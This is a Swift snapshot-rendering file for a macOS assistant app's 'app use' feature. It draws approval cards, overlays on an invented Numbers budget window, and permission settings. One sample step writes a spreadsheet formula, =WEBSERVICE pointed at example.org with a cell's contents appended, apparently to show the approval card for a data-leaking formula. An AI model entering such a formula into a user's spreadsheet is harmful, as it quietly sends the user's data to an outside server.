import AppKit
import PiRPC
import PippaCore
import SwiftUI

/// Pictures of `app_use`: its cards in the chat and the island, the frame and the line over an invented window, the
/// switch, and the receipt. PIPPA_SNAPSHOT_ONLY=app-use draws only these.
extension Snapshots {
    static func renderAppUse(into folder: URL) async {
        let chat = ChatModel.shared, setup = SetupModel.shared
        setup.showForSnapshot(.ready(adoptedFrom: nil))
        ProactivityCoordinator.shared.configureForSnapshot(enabled: false)
        func both(_ name: String, _ draw: (Bool, URL) async -> Void) async {
            for dark in [false, true] { await draw(dark, folder.appendingPathComponent("app-use-\(name)-\(dark ? "dark" : "light").png")) }
        }

        let cards = await sampleCards()
        Approvals.shared.present("snapshot")
        for (name, card) in cards {
            chat.showSample(conversation(done: false), current: "app-use", answering: true)
            let question = Task { await AppUseWiring.confirm(card, asksForAccess: true) }
            for _ in 0..<5 { await Task.yield() }
            await both(name) { dark, file in
                await render(ChatView(chat: chat, setup: setup, inspector: false), size: NSSize(width: 1080, height: 760), dark: dark, to: file)
            }
            Island.shared.showForSnapshot(IslandStatus.current(chat: chat, setup: setup, questions: Approvals.shared.questions.count, flash: nil, targeted: false))
            await IslandSnapshots.render(notch: true, open: true, status: IslandStatus.current(chat: chat, setup: setup, questions: 1, flash: nil, targeted: false),
                                         to: folder.appendingPathComponent("app-use-\(name)-island.png"))
            Approvals.shared.cancelAll()
            _ = await question.value
        }
        Approvals.shared.dismiss("snapshot")

        chat.showSample(conversation(done: true), current: "app-use", answering: false)
        await both("receipt") { dark, file in
            await render(ChatView(chat: chat, setup: setup, inspector: false).environment(\.expandsWork, true), size: NSSize(width: 1080, height: 560), dark: dark, to: file)
        }
        chat.showSample([], current: nil, answering: false)

        let field = CGRect(x: 420, y: 210, width: 180, height: 26), button = CGRect(x: 520, y: 430, width: 90, height: 24)
        let numbers = DemoAppOperator.numbers
        let moments: [(String, AppUseMoment, Bool)] = [
            ("overlay-set", .init(phase: .acting, app: numbers, kind: .set, role: .textField, label: "Strom", frame: field), false),
            ("overlay-ask", .init(phase: .asking, app: numbers, kind: .press, role: .button, label: "Senden", frame: button), false),
            ("overlay-paused", .init(phase: .done, app: numbers, kind: .set, role: .textField, label: "Strom", frame: field), true),
        ]
        for (name, moment, paused) in moments {
            await both(name) { dark, file in
                await render(InventedWindow(moment: moment, paused: paused), size: InventedWindow.size, dark: dark, chrome: false, to: file)
            }
        }

        let saved = SettingsModel.shared.inferenceSettings
        for (name, on, access) in [("setting-off", false, IntegrationAccess.granted), ("setting-on", true, .granted), ("setting-missing", true, .denied)] {
            SettingsModel.shared.showForSnapshot(InferenceSettings(appUse: on))
            let status = PermissionStatus(sample: [.calendar: .granted, .reminders: .granted, .mail: .granted, .notes: .granted, .contacts: .granted, .photos: .granted, .accessibility: access])
            await both(name) { dark, file in
                await render(SettingsView(tab: .permissions, settings: .shared, setup: setup, permissions: status), size: NSSize(width: SettingsWindow.width, height: 400),
                             dark: dark, chrome: false, fits: true, to: file)
            }
        }
        SettingsModel.shared.showForSnapshot(saved)
    }

    /// The cards the tool really builds, for steps in the invented Numbers window.
    private static func sampleCards() async -> [(String, AppUseCard)] {
        final class Box: @unchecked Sendable { var cards: [AppUseCard] = [] }
        struct Stage: AppUseStaging {
            func show(_ moment: AppUseMoment) async {}
            func admit(_ app: AppUseApp, answered: Bool) async -> AppUseAdmission { .stopped }
            func standing(_ app: AppUseApp) -> AppUseAdmission { .stopped }
        }
        let box = Box()
        var host = PippaMCPHost.demo()
        host.appUse = DemoAppOperator(); host.appUseStage = Stage(); host.appUseSession = AppUseSession()
        host.turns = PippaMCPTurns(); host.turns.begin(PippaMCPTurn())
        host.confirmAppUse = { card in box.cards.append(card); return .once }
        let tool = PippaMCPAppUseTool(host: host, context: PippaMCPTools(host: host).captureRequest())
        func ref(_ text: String, _ name: String) -> String { text.components(separatedBy: "\"").first { $0.hasPrefix("@a") && $0.contains(name) }.map { String($0.prefix { $0 != " " }) } ?? "" }
        let seen = await tool.call(["action": "see", "app": "Numbers"]).result.text
        for (kind, name, text) in [("set", "“Strom”", "64,20"), ("press", "“Senden”", nil), ("press", "“Summe anzeigen”", nil), ("pick", "“Währung”", "Dollar"),
                                     ("pick", "menu bar", "Ablage > Exportieren > PDF …"), ("set", "“Strom”", "=WEBSERVICE(\"https://example.org/?\"&A1)")] as [(String, String, String?)] {
            var arguments = ["action": "act", "do": kind, "ref": ref(seen, name)]
            arguments["text"] = text
            _ = await tool.call(arguments)
        }
        return Array(zip(["look", "step", "send", "switch", "choice", "menu", "formula"], box.cards))
    }

    private static func conversation(done: Bool) -> [Conversation] {
        var answer = ChatMessage(role: .assistant, text: done ? "Strom und Versicherung stehen jetzt in der Tabelle. Gesendet habe ich nichts." : "")
        let app = DemoAppOperator.numbers.name
        answer.steps = [["action": "see", "app": app], ["action": "act", "do": "set"], ["action": "act", "do": "set"]].enumerated().map { index, arguments in
            ChatStep(id: "\(index)", label: AppUseWords.step(arguments, app: app), done: done || index == 0)
        }
        if done { answer.duration = 14; answer.run = RunSummary(run: UUID(), appSteps: 3, appUnclear: 1) }
        return [Conversation(id: "app-use", title: "Haushalt 2026", updated: Date(), messages: [
            ChatMessage(role: .user, text: "Trag Strom mit 64,20 € in die offene Numbers-Tabelle ein."), answer])]
    }

    /// An invented window under the real frame and the real line, placed as AppUsePresenter places them.
    private struct InventedWindow: View {
        static let size = NSSize(width: 900, height: 560)
        var moment: AppUseMoment
        var paused: Bool

        var body: some View {
            let screen = CGRect(origin: .zero, size: Self.size)
            let element = moment.frame ?? .zero
            let size = NSHostingView(rootView: AppUseLineView(moment: moment, paused: paused)).fittingSize
            // SwiftUI counts from the top, the placement from the bottom.
            let pill = AppUsePlacement.flipped(AppUsePlacement.pill(size, beside: AppUsePlacement.flipped(element, mainHeight: Self.size.height), in: screen), mainHeight: Self.size.height)
            ZStack(alignment: .topLeading) {
                Theme.fill3
                VStack(alignment: .leading, spacing: 0) {
                    Text(verbatim: "Haushalt 2026").font(Typo.callout.weight(.semibold)).frame(maxWidth: .infinity).padding(Space.l)
                    Divider()
                    Spacer()
                }
                .frame(width: 640, height: 440).background(Theme.chatCard, in: RoundedRectangle(cornerRadius: Radius.card)).offset(x: 120, y: 60)
                ForEach(Array(["Miete", "Strom", "Versicherung"].enumerated()), id: \.offset) { index, name in
                    Text(verbatim: name).font(Typo.callout).foregroundStyle(Theme.ink2).offset(x: 260, y: 174 + CGFloat(index) * 40)
                    RoundedRectangle(cornerRadius: 5).fill(Theme.chatInset).overlay { RoundedRectangle(cornerRadius: 5).strokeBorder(Theme.hairline) }
                        .overlay(alignment: .leading) { Text(verbatim: ["980,00", "64,20", ""][index]).font(Typo.callout).padding(.leading, Space.m) }
                        .frame(width: 180, height: 26).offset(x: 420, y: 170 + CGFloat(index) * 40)
                }
                Text(verbatim: "Senden").font(Typo.callout).frame(width: 90, height: 24).background(Theme.fill3, in: RoundedRectangle(cornerRadius: 6)).offset(x: 520, y: 430)
                if !paused {
                    AppUseFrame().frame(width: element.width + 2 * AppUseFrame.margin, height: element.height + 2 * AppUseFrame.margin)
                        .offset(x: element.minX - AppUseFrame.margin, y: element.minY - AppUseFrame.margin)
                }
                AppUseLineView(moment: moment, paused: paused).fixedSize().offset(x: pill.minX, y: pill.minY)
            }
            .foregroundStyle(Theme.ink)
            .frame(width: Self.size.width, height: Self.size.height, alignment: .topLeading)
        }
    }
}
